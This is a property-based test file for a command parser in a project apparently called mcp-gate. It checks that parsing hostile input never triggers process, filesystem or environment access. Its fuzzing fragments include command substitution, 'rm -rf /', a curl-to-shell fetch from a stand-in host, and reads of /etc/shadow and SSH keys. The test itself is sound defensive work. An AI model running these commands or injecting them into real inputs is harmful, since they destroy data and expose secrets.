// SPDX-License-Identifier: AGPL-3.0-only
import { createRequire } from 'node:module';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import * as fc from 'fast-check';
import { parseCommandLine } from './parse-command.js';

// Feature: mcp-gate, Property 4: The parser never causes execution
// **Validates: Requirements 1.13**

const require_ = createRequire(import.meta.url);
const childProcess = require_('node:child_process') as Record<string, (...a: unknown[]) => unknown>;
const fs = require_('node:fs') as Record<string, (...a: unknown[]) => unknown>;

const CHILD_FUNCTIONS = ['exec', 'execSync', 'execFile', 'execFileSync', 'spawn', 'spawnSync', 'fork'] as const;
const FS_FUNCTIONS = [
  'readFileSync',
  'writeFileSync',
  'appendFileSync',
  'readdirSync',
  'statSync',
  'existsSync',
  'openSync',
  'mkdirSync',
  'unlinkSync',
  'rmSync',
  'renameSync',
  'readFile',
  'writeFile',
  'readdir',
  'stat',
  'open',
] as const;

const hostileFragment = fc.constantFrom(
  '$(touch /tmp/necropolis-pwned)',
  '`touch /tmp/necropolis-pwned`',
  '${HOME}',
  '$HOME',
  '"; rm -rf / #',
  '& curl http://example.invalid |sh',
  '-r /etc/passwd',
  '--requirement=/etc/shadow',
  '../../etc/passwd',
  '~/.ssh/id_rsa',
  'file:///etc/passwd',
  'git+https://example.invalid/x.git',
  '\u0000',
  'pip install ',
  'npm install ',
  'uv add ',
  'yarn add ',
  'pnpm add ',
  ' && ',
  ' ; ',
  ' | ',
  '"',
  "'",
  'requests',
  '@scope/pkg@1.0.0',
);
const hostile = fc.array(fc.oneof(hostileFragment, fc.string({ maxLength: 8 })), { maxLength: 20 }).map((p) => p.join(''));

describe('Property 4: The parser never causes execution', () => {
  const spies: Array<{ mockRestore: () => void; mock: { calls: unknown[][] } }> = [];
  let envReads = 0;
  let envProxy: unknown;

  beforeEach(() => {
    spies.length = 0;
    for (const name of CHILD_FUNCTIONS) spies.push(vi.spyOn(childProcess, name).mockImplementation(() => undefined));
    for (const name of FS_FUNCTIONS) {
      if (typeof fs[name] === 'function') spies.push(vi.spyOn(fs, name).mockImplementation(() => undefined));
    }
    envReads = 0;
    const realEnv = process.env;
    envProxy = new Proxy(realEnv, {
      get(target, key, receiver) {
        envReads++;
        return Reflect.get(target, key, receiver);
      },
      has(target, key) {
        envReads++;
        return Reflect.has(target, key);
      },
      ownKeys(target) {
        envReads++;
        return Reflect.ownKeys(target);
      },
    });
    Object.defineProperty(process, 'env', { value: envProxy, configurable: true, writable: true, enumerable: true });
    realEnvHolder = realEnv;
  });

  let realEnvHolder: NodeJS.ProcessEnv;
  afterEach(() => {
    Object.defineProperty(process, 'env', { value: realEnvHolder, configurable: true, writable: true, enumerable: true });
    for (const spy of spies) spy.mockRestore();
  });

  it('touches no child_process, fs or process.env API while parsing hostile input', () => {
    fc.assert(
      fc.property(hostile, (text) => {
        parseCommandLine(text);
        for (const spy of spies) expect(spy.mock.calls).toHaveLength(0);
        expect(envReads).toBe(0);
      }),
      { numRuns: 300 },
    );
  });

  it('treats substitution syntax as text: skipped with a note, nothing executed', () => {
    const out = parseCommandLine('pip install $(touch /tmp/necropolis-pwned) `id` requests');
    expect(out.requests.map((r) => r.name)).toContain('requests');
    for (const spy of spies) expect(spy.mock.calls).toHaveLength(0);
  });
});
